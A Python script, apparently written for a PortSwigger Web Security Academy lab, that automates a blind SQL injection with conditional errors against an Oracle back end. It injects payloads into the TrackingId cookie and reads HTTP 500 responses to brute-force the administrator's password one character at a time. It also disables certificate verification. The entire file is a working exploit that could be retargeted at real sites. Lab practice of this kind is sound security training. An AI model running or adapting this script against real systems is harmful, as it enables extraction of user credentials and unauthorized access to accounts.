#!/usr/bin/env python3
from pwn import *
import requests
import signal
import sys
import string
import urllib3

# Desactivar advertencias de certificados SSL no verificados
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Manejar Ctrl+C para salir limpiamente
def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

signal.signal(signal.SIGINT, def_handler)

# Variables globales
url = 'https://0af8009c037231b3817b6b5e008a007b.web-security-academy.net/'
tracking_id = 'r8CCBpxXJBtRguQe'
characters = string.ascii_lowercase + string.digits

def makeSQLi():
    password = ''
    p1 = log.progress("Fuerza bruta SQLi")
    p1.status("Iniciando ataque Blind SQLi (Conditional Errors)...")

    p2 = log.progress("Password")

    # Rango de posiciones (1 al 20; amplía si la contraseña es más larga)
    for position in range(1, 21):
        found_char = False
        for char in characters:
            payload = f"'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator' AND SUBSTR(password,{position},1)='{char}')||'"
            cookies = {
                'TrackingId': tracking_id + payload
            }

            p1.status(f"Probando posición {position}: {char}")

            try:
                r = requests.get(url, cookies=cookies, verify=False, timeout=10)
            except requests.RequestException as e:
                log.failure(f"Error de conexión: {e}")
                sys.exit(1)

            # En Oracle, TO_CHAR(1/0) provoca un HTTP 500 cuando el carácter coincide
            if r.status_code == 500:
                password += char
                p2.status(password)
                found_char = True
                break

        # Si recorrió todos los caracteres y no encontró ninguno, ya terminó la contraseña
        if not found_char:
            break

    p1.success("Proceso finalizado")
    p2.success(password)

if __name__ == '__main__':
    makeSQLi()
